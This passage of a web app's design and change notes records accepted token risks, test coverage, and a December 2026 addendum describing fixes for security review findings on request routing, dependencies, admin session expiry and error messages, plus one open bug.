- **Residual risks (accepted):** player tokens never expire (same as admin session tokens, which also live until restart); a leaked token lets whoever holds it sync a fake player state for that one venue and drain its pending requests, until the host revokes it. There is no per-venue file locking beyond the existing atomic-write pattern (last write wins). The player state files under `players/` are not covered by `install.sh` backup/rollback, which backs up code only; they are runtime state like `hosts/`, and a reinstall keeps them in place because the installer never deletes the app directory.

### Tests (v3.7)

Full record in TESTS.md: 40+ checks covering the player link flow (token generate/sync/inbox/ack, 401/404, admin view, command, dismiss, catalog search, request routing to the player, H1 live checks, H2 checks) plus the v3.6 regression set for the touched areas (wizard one-venue, local requests for an unlinked venue, rotation endpoints).

## v3.9.9 addendum (2026-12-03) - phase 1 fixes from the December review

Change record: `2026-12-03 | Ken | Claude Code | Claude Opus 5.5 | Recorded the fixes for review findings H1, H2, M3 and M6 (cleanup plan 1.1 to 1.4, 1.6, 3.1).`

Finding IDs are from `docs/technical-review.md`. Tests are in `tests/` and run with `npm test` (43 tests, all pass). See TESTS.md.

- **H1 (public requests misrouted to the owner):** fixed. `resolvePublicHost()` returns nothing for an explicit `venueId` or `code` that does not match a live venue (unknown or deleted), and the ten public routes answer 404 through `publicHostOr404()`. Only a request with neither value falls back to the owner's venue. `tests/routing.test.js`.
- **H2 (dependencies):** fixed. `package-lock.json` is committed. `nodemailer` is 10.6.3; `npm audit --omit=dev` reports 0 vulnerabilities. Node 20 is now the minimum (`install.sh` updated). `tests/email.test.js`.
- **M3 (admin sessions never expire):** fixed for the idle part. `ADMIN_IDLE_TIMEOUT_MS` is 12 hours, with sliding refresh on every admin call. Password change and reset already ended sessions; now covered by tests. The token is still kept in `sessionStorage`; the CSP part of M3 stays open (plan 3.9). The note in the v3.7 addendum above that admin tokens "live until restart" is no longer true. `tests/session.test.js`.
- **M6 (internal error text sent to clients):** fixed. `req.body` is guarded once by middleware. The global error handler logs the real error and returns a generic message; only messages written for users pass through. `tests/errors.test.js`.
- **New, not fixed:** `GET /api/songs?q=a&q=b` throws, because a repeated query key arrives as an array. Since this release it gets a generic 500 and is logged, with no internal text. Should get its own small fix.
- 2026-12-03 | Ken | Claude Code | Claude Opus 5.5 | The repeated-key crash also affects `/api/my-history` (`name`, `initials`) and the owner's song list search. Tracked as cleanup plan item 1.9; the old `?venue=` link page gap is item 1.8.

